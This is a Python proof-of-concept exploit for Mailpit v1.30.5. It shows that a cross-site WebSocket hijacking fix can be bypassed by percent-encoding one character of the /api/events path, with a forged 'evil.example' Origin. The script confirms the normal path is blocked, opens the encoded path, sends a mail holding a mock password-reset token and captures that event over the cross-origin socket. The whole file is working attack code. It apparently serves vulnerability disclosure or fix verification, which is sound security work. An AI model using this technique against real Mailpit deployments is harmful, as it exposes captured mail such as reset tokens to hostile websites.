#!/usr/bin/env python3
"""Mailpit v1.30.5: CSWSH fix bypass via percent-encoded WebSocket path.
Usage: python3 -I proof.py http://127.0.0.1:8025 [smtp_port]"""
import base64, json, os, smtplib, socket, sys, time, uuid
from email.message import EmailMessage
from urllib.parse import urlparse

EVIL = "http://evil.example"

def handshake(host, port, path, origin):
    s = socket.create_connection((host, port), timeout=10)
    key = base64.b64encode(os.urandom(16)).decode()
    req = (f"GET {path} HTTP/1.1\r\nHost: {host}:{port}\r\n"
           "Upgrade: websocket\r\nConnection: Upgrade\r\n"
           f"Sec-WebSocket-Key: {key}\r\nSec-WebSocket-Version: 13\r\n"
           f"Origin: {origin}\r\n\r\n")
    s.sendall(req.encode())
    buf = b""
    while b"\r\n\r\n" not in buf:
        d = s.recv(4096)
        if not d:
            break
        buf += d
    head, _, rest = buf.partition(b"\r\n\r\n")
    status = int(head.split(b" ", 2)[1]) if head.startswith(b"HTTP/") else 0
    return s, status, rest

def read_frames(s, rest, deadline):
    buf = rest
    while time.time() < deadline:
        while len(buf) >= 2:
            b0, b1 = buf[0], buf[1]
            ln = b1 & 0x7F; off = 2
            if ln == 126:
                if len(buf) < 4: break
                ln = int.from_bytes(buf[2:4], "big"); off = 4
            elif ln == 127:
                if len(buf) < 10: break
                ln = int.from_bytes(buf[2:10], "big"); off = 10
            if len(buf) < off + ln: break
            payload = buf[off:off + ln]; buf = buf[off + ln:]
            yield b0 & 0x0F, payload
        s.settimeout(max(0.1, deadline - time.time()))
        try:
            d = s.recv(65536)
        except socket.timeout:
            return
        if not d:
            return
        buf += d

def main():
    base = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8025"
    u = urlparse(base)
    host, port = u.hostname, u.port or 80
    smtp_port = int(sys.argv[2]) if len(sys.argv) > 2 else 1025
    root = u.path.rstrip("/")

    # Control: the fixed endpoint rejects a foreign Origin.
    s, st, _ = handshake(host, port, root + "/api/events", EVIL)
    s.close()
    print(f"[control] {root}/api/events  Origin={EVIL} -> HTTP {st}")
    if st != 403:
        print("control failed: expected 403 for cross-origin websocket"); sys.exit(1)

    # Gap: same endpoint, one character percent-encoded.
    path = root + "/%61pi/events"
    s, st, rest = handshake(host, port, path, EVIL)
    print(f"[gap]     {path}  Origin={EVIL} -> HTTP {st}")
    if st != 101:
        print("gap not shown: websocket not upgraded"); sys.exit(1)

    secret = "secret-" + uuid.uuid4().hex
    m = EmailMessage()
    m["From"] = "victim-app@example.com"; m["To"] = "dev@example.com"
    m["Subject"] = f"Password reset {secret}"; m.set_content("reset token " + secret)
    with smtplib.SMTP(host, smtp_port, timeout=10) as c:
        c.send_message(m)
    print(f"[gap]     sent mail via SMTP with subject containing {secret}")

    for op, payload in read_frames(s, rest, time.time() + 10):
        if op == 1 and secret.encode() in payload:
            ev = json.loads(payload)
            d = ev.get("Data", {})
            print(f"[gap]     cross-origin socket received event {ev.get('Type')}: "
                  f"From={d.get('From')} Subject={d.get('Subject')!r}")
            s.close()
            print("PROOF: OK"); sys.exit(0)
    s.close()
    print("gap not shown: no event with the secret received"); sys.exit(1)

if __name__ == "__main__":
    main()
